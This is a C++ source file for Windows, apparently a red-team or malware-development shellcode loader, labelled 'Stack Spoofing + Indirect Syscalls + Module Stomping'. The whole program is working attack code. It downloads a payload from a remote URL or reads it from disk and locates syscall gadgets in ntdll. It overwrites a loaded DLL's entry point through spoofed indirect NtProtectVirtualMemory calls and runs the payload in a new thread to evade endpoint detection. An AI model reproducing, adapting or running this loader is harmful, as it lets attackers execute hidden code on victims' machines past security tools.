// 3.3 Combined loader: Stack Spoofing + Indirect Syscalls + Module Stomping
// LoadLibrary(target DLL) -> find AddressOfEntryPoint ->
// NtProtectVirtualMemory(RW) via spoofed indirect syscall -> memcpy payload ->
// NtProtectVirtualMemory(restore) via spoofed indirect syscall ->
// CreateThread(start = DLL entry point)
#include <windows.h>
#include <wininet.h>

#include <algorithm>
#include <cctype>
#include <cstdio>
#include <cstring>
#include <fstream>
#include <iostream>
#include <string>
#include <vector>

#pragma comment(lib, "wininet.lib")

extern "C" LONG Patch(void* fn, int nArgs, void* gadget, ...);
extern "C" void SpoofNtAllocateVirtualMemory();
extern "C" void SpoofNtProtectVirtualMemory();

struct Config {
    std::string type;
    std::string path;
    std::string dll;
    std::string function;
};

struct SpoofContext {
    PVOID Gadget;
    PVOID SyscallGadget;
    bool Ready;
};

static std::string Trim(const std::string& s) {
    size_t start = 0;
    while (start < s.size() && std::isspace(static_cast<unsigned char>(s[start]))) start++;
    size_t end = s.size();
    while (end > start && std::isspace(static_cast<unsigned char>(s[end - 1]))) end--;
    return s.substr(start, end - start);
}

static std::string ToLower(std::string s) {
    std::transform(s.begin(), s.end(), s.begin(), [](unsigned char c) { return static_cast<char>(std::tolower(c)); });
    return s;
}

static std::string GetModuleDir() {
    char path[MAX_PATH] = {};
    DWORD len = GetModuleFileNameA(NULL, path, MAX_PATH);
    std::string full(path, len);
    size_t pos = full.find_last_of("\\/");
    return (pos == std::string::npos) ? "." : full.substr(0, pos);
}

static std::string DirName(const std::string& path) {
    size_t pos = path.find_last_of("\\/");
    return (pos == std::string::npos) ? "." : path.substr(0, pos);
}

static bool IsAbsolutePath(const std::string& p) {
    if (p.size() >= 2 && p[1] == ':') return true;
    return !p.empty() && (p[0] == '\\' || p[0] == '/');
}

static std::string JoinPath(const std::string& dir, const std::string& file) {
    if (dir.empty() || dir == ".") return file;
    if (dir.back() == '\\' || dir.back() == '/') return dir + file;
    return dir + "\\" + file;
}

static bool FileExists(const std::string& path) {
    DWORD attrs = GetFileAttributesA(path.c_str());
    return attrs != INVALID_FILE_ATTRIBUTES && !(attrs & FILE_ATTRIBUTE_DIRECTORY);
}

static bool LoadConfig(const std::string& file, Config& cfg) {
    std::ifstream in(file);
    if (!in) return false;
    std::string line;
    while (std::getline(in, line)) {
        line = Trim(line);
        if (line.empty() || line[0] == '#' || line[0] == ';') continue;
        size_t eq = line.find('=');
        if (eq == std::string::npos) continue;
        std::string key = ToLower(Trim(line.substr(0, eq)));
        std::string value = Trim(line.substr(eq + 1));
        if (key == "type") cfg.type = ToLower(value);
        else if (key == "path") cfg.path = value;
        else if (key == "dll") cfg.dll = value;
        else if (key == "function") cfg.function = value;
    }
    return !cfg.type.empty() && !cfg.path.empty() && !cfg.dll.empty();
}

static bool ReadLocalFile(const std::string& path, std::vector<BYTE>& out) {
    std::ifstream in(path, std::ios::binary);
    if (!in) return false;
    in.seekg(0, std::ios::end);
    std::streamoff size = in.tellg();
    if (size <= 0) return false;
    in.seekg(0, std::ios::beg);
    out.resize(static_cast<size_t>(size));
    in.read(reinterpret_cast<char*>(out.data()), size);
    return true;
}

static bool DownloadRemote(const std::string& url, std::vector<BYTE>& out) {
    HINTERNET hInternet = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
    if (!hInternet) return false;
    HINTERNET hUrl = InternetOpenUrlA(hInternet, url.c_str(), NULL, 0, INTERNET_FLAG_RELOAD, 0);
    if (!hUrl) {
        InternetCloseHandle(hInternet);
        return false;
    }
    BYTE buf[4096];
    DWORD read = 0;
    while (InternetReadFile(hUrl, buf, sizeof(buf), &read) && read > 0) {
        out.insert(out.end(), buf, buf + read);
    }
    InternetCloseHandle(hUrl);
    InternetCloseHandle(hInternet);
    return !out.empty();
}

static bool FindPatternInModule(HMODULE hMod, const BYTE* pattern, size_t patLen, PVOID* out) {
    auto base = reinterpret_cast<BYTE*>(hMod);
    auto dos = reinterpret_cast<PIMAGE_DOS_HEADER>(base);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    auto nt = reinterpret_cast<PIMAGE_NT_HEADERS64>(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;

    auto sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (!(sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        BYTE* start = base + sec[i].VirtualAddress;
        size_t size = sec[i].Misc.VirtualSize;
        if (size < patLen) continue;
        for (size_t off = 0; off + patLen <= size; off++) {
            if (memcmp(start + off, pattern, patLen) == 0) {
                *out = start + off;
                return true;
            }
        }
    }
    return false;
}

static SpoofContext InitSpoofContext() {
    SpoofContext ctx = {NULL, NULL, false};
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) hNtdll = LoadLibraryA("ntdll.dll");
    if (!hNtdll) return ctx;

    const BYTE callR12[] = {0x41, 0xFF, 0xD4};
    const BYTE syscallRet[] = {0x0F, 0x05, 0xC3};
    PVOID gadget = NULL;
    PVOID syscallGadget = NULL;
    if (FindPatternInModule(hNtdll, callR12, sizeof(callR12), &gadget) &&
        FindPatternInModule(hNtdll, syscallRet, sizeof(syscallRet), &syscallGadget)) {
        ctx.Gadget = gadget;
        ctx.SyscallGadget = syscallGadget;
        ctx.Ready = true;
    }
    return ctx;
}

static PVOID GetTargetAndRoom(HMODULE hModule, const std::string& functionName, size_t* roomOut) {
    auto base = reinterpret_cast<BYTE*>(hModule);
    auto dos = reinterpret_cast<PIMAGE_DOS_HEADER>(base);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    auto nt = reinterpret_cast<PIMAGE_NT_HEADERS64>(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return NULL;

    PVOID target = NULL;
    DWORD targetRva = 0;
    if (!functionName.empty()) {
        target = reinterpret_cast<PVOID>(GetProcAddress(hModule, functionName.c_str()));
        if (!target) return NULL;
        targetRva = static_cast<DWORD>(reinterpret_cast<BYTE*>(target) - base);
    } else {
        targetRva = nt->OptionalHeader.AddressOfEntryPoint;
        if (targetRva == 0) return NULL;
        target = base + targetRva;
    }

    auto sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        DWORD start = sec[i].VirtualAddress;
        DWORD size = sec[i].Misc.VirtualSize ? sec[i].Misc.VirtualSize : sec[i].SizeOfRawData;
        if (targetRva >= start && targetRva < start + size) {
            *roomOut = static_cast<size_t>((start + size) - targetRva);
            return target;
        }
    }
    return NULL;
}

static std::string ResolveDllPath(const std::string& dll, const std::string& configDir) {
    if (IsAbsolutePath(dll)) return dll;
    std::string candidate = JoinPath(configDir, dll);
    if (FileExists(candidate)) return candidate;
    return dll;
}

static void DescribeAddress(DWORD64 addr) {
    HMODULE hMod = NULL;
    if (GetModuleHandleExA(GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS | GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
                           reinterpret_cast<LPCSTR>(addr), &hMod) && hMod) {
        char path[MAX_PATH] = {};
        GetModuleFileNameA(hMod, path, MAX_PATH);
        fprintf(stderr, "  %p  %s+0x%llX\n", reinterpret_cast<PVOID>(addr), path,
                static_cast<unsigned long long>(addr - reinterpret_cast<DWORD64>(hMod)));
    } else {
        fprintf(stderr, "  %p  <unbacked/unknown>\n", reinterpret_cast<PVOID>(addr));
    }
}

static LONG CALLBACK CrashHandler(PEXCEPTION_POINTERS ep) {
    auto rec = ep->ExceptionRecord;
    auto ctx = ep->ContextRecord;
    if (rec->ExceptionCode == 0x80000003) return EXCEPTION_CONTINUE_SEARCH;
    fprintf(stderr, "\n[!] EXCEPTION code=0x%08lX RIP=%p\n", rec->ExceptionCode, rec->ExceptionAddress);
    if (rec->ExceptionCode == EXCEPTION_ACCESS_VIOLATION) {
        const char* kind = rec->ExceptionInformation[0] == 8 ? "EXECUTE"
                         : (rec->ExceptionInformation[0] ? "WRITE" : "READ");
        fprintf(stderr, "[!] Access violation (%s) at address %p\n", kind,
                reinterpret_cast<PVOID>(rec->ExceptionInformation[1]));
    }
    fprintf(stderr, "RAX=%p RBX=%p RCX=%p RDX=%p\n", reinterpret_cast<PVOID>(ctx->Rax),
            reinterpret_cast<PVOID>(ctx->Rbx), reinterpret_cast<PVOID>(ctx->Rcx), reinterpret_cast<PVOID>(ctx->Rdx));
    fprintf(stderr, "RSI=%p RDI=%p RBP=%p RSP=%p\n", reinterpret_cast<PVOID>(ctx->Rsi),
            reinterpret_cast<PVOID>(ctx->Rdi), reinterpret_cast<PVOID>(ctx->Rbp), reinterpret_cast<PVOID>(ctx->Rsp));
    fprintf(stderr, "R8=%p R9=%p R10=%p R11=%p\n", reinterpret_cast<PVOID>(ctx->R8), reinterpret_cast<PVOID>(ctx->R9),
            reinterpret_cast<PVOID>(ctx->R10), reinterpret_cast<PVOID>(ctx->R11));
    fprintf(stderr, "R12=%p R13=%p R14=%p R15=%p\n", reinterpret_cast<PVOID>(ctx->R12), reinterpret_cast<PVOID>(ctx->R13),
            reinterpret_cast<PVOID>(ctx->R14), reinterpret_cast<PVOID>(ctx->R15));
    if (rec->ExceptionCode == EXCEPTION_ACCESS_VIOLATION) {
        fprintf(stderr, "Fault address module: ");
        DescribeAddress(rec->ExceptionInformation[1]);
    }
    fprintf(stderr, "RAX module: "); DescribeAddress(ctx->Rax);
    fprintf(stderr, "RDX module: "); DescribeAddress(ctx->Rdx);
    fprintf(stderr, "R8 module: ");  DescribeAddress(ctx->R8);
    fprintf(stderr, "R9 module: ");  DescribeAddress(ctx->R9);
    if (rec->ExceptionInformation[0] != 8) {
        fprintf(stderr, "RIP bytes: ");
        auto* p = reinterpret_cast<unsigned char*>(ctx->Rip);
        for (int i = 0; i < 16; i++) fprintf(stderr, "%02X ", p[i]);
        fprintf(stderr, "\n");
    }
    fprintf(stderr, "Stack qwords:\n");
    auto* sp = reinterpret_cast<DWORD64*>(ctx->Rsp);
    for (int i = 0; i < 48; i++) {
        DWORD64 v = sp[i];
        if (v < 0x10000) continue;
        HMODULE hMod = NULL;
        if (GetModuleHandleExA(GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS | GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
                               reinterpret_cast<LPCSTR>(v), &hMod) && hMod) {
            char path[MAX_PATH] = {};
            GetModuleFileNameA(hMod, path, MAX_PATH);
            fprintf(stderr, "  [rsp+0x%02X] %p  %s+0x%llX\n", i * 8, reinterpret_cast<PVOID>(v),
                    path, static_cast<unsigned long long>(v - reinterpret_cast<DWORD64>(hMod)));
        } else {
            fprintf(stderr, "  [rsp+0x%02X] %p  <unbacked/unknown>\n", i * 8, reinterpret_cast<PVOID>(v));
        }
    }
    fflush(stderr);
    return EXCEPTION_CONTINUE_SEARCH;
}

int main(int argc, char** argv) {
    AddVectoredExceptionHandler(1, CrashHandler);
    std::string exeDir = GetModuleDir();
    std::string configPath;

    if (argc > 1) {
        configPath = argv[1];
    } else if (FileExists(JoinPath(exeDir, "config.conf"))) {
        configPath = JoinPath(exeDir, "config.conf");
    } else if (FileExists(JoinPath(exeDir, "..\\config.conf"))) {
        configPath = JoinPath(exeDir, "..\\config.conf");
    } else {
        std::cerr << "[-] config.conf not found" << std::endl;
        return 1;
    }

    Config cfg;
    if (!LoadConfig(configPath, cfg)) {
        std::cerr << "[-] Failed to parse config (need type, path, dll): " << configPath << std::endl;
        return 1;
    }

    std::vector<BYTE> payload;
    std::string configDir = DirName(configPath);

    if (cfg.type == "local-file") {
        std::string filePath = IsAbsolutePath(cfg.path) ? cfg.path : JoinPath(configDir, cfg.path);
        if (!ReadLocalFile(filePath, payload)) {
            std::cerr << "[-] Failed to read local file: " << filePath << std::endl;
            return 1;
        }
        std::cout << "[+] Loaded " << payload.size() << " bytes from " << filePath << std::endl;
    } else if (cfg.type == "remote-url") {
        if (!DownloadRemote(cfg.path, payload)) {
            std::cerr << "[-] Failed to download: " << cfg.path << std::endl;
            return 1;
        }
        std::cout << "[+] Downloaded " << payload.size() << " bytes from " << cfg.path << std::endl;
    } else {
        std::cerr << "[-] Unknown type in config: " << cfg.type << std::endl;
        return 1;
    }

    SpoofContext ctx = InitSpoofContext();
    if (!ctx.Ready) {
        std::cerr << "[-] Failed to locate ntdll gadgets" << std::endl;
        return 1;
    }
    std::cout << "[+] ntdll call r12 gadget at " << ctx.Gadget << std::endl;
    std::cout << "[+] ntdll syscall;ret gadget at " << ctx.SyscallGadget << std::endl;

    std::string dllPath = ResolveDllPath(cfg.dll, configDir);
    HMODULE hModule = LoadLibraryExA(dllPath.c_str(), NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (!hModule) {
        std::cerr << "[-] LoadLibraryEx failed for " << dllPath << ": " << GetLastError() << std::endl;
        return 1;
    }
    std::cout << "[+] Loaded module " << dllPath << " at " << hModule << std::endl;

    size_t room = 0;
    PVOID uEntryPoint = GetTargetAndRoom(hModule, cfg.function, &room);
    if (!uEntryPoint) {
        std::cerr << "[-] Failed to locate target function/entry point" << std::endl;
        return 1;
    }
    if (payload.size() > room) {
        std::cerr << "[-] Payload (" << payload.size() << ") larger than room after target (" << room << ")" << std::endl;
        return 1;
    }
    std::cout << "[+] Target " << (cfg.function.empty() ? "entry point" : cfg.function) << " at " << uEntryPoint
              << " (room: " << room << " bytes)" << std::endl;

    PVOID baseAddress = uEntryPoint;
    SIZE_T regionSize = payload.size();
    DWORD oldProtect = 0;
    LONG status = Patch(reinterpret_cast<PVOID>(&SpoofNtProtectVirtualMemory), 6, ctx.Gadget,
                        reinterpret_cast<PVOID>(static_cast<INT_PTR>(-1)),
                        &baseAddress,
                        &regionSize,
                        reinterpret_cast<PVOID>(static_cast<UINT_PTR>(PAGE_READWRITE)),
                        &oldProtect,
                        ctx.SyscallGadget);
    if (status < 0) {
        std::cerr << "[-] NtProtectVirtualMemory(RW) failed: 0x" << std::hex << status << std::endl;
        return 1;
    }

    memcpy(uEntryPoint, payload.data(), payload.size());

    baseAddress = uEntryPoint;
    regionSize = payload.size();
    DWORD dummyProtect = 0;
    status = Patch(reinterpret_cast<PVOID>(&SpoofNtProtectVirtualMemory), 6, ctx.Gadget,
                   reinterpret_cast<PVOID>(static_cast<INT_PTR>(-1)),
                   &baseAddress,
                   &regionSize,
                   reinterpret_cast<PVOID>(static_cast<UINT_PTR>(oldProtect)),
                   &dummyProtect,
                   ctx.SyscallGadget);
    if (status < 0) {
        std::cerr << "[-] NtProtectVirtualMemory(restore) failed: 0x" << std::hex << status << std::endl;
        return 1;
    }
    std::cout << "[+] Stomped target and restored protection (" << oldProtect << ")" << std::endl;

    DWORD threadId = 0;
    HANDLE hThread = CreateThread(NULL, 0, reinterpret_cast<LPTHREAD_START_ROUTINE>(uEntryPoint), NULL, 0, &threadId);
    if (!hThread) {
        std::cerr << "[-] CreateThread failed: " << GetLastError() << std::endl;
        return 1;
    }

    std::cout << "[+] Thread running at stomped target " << uEntryPoint << std::endl;
    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    return 0;
}
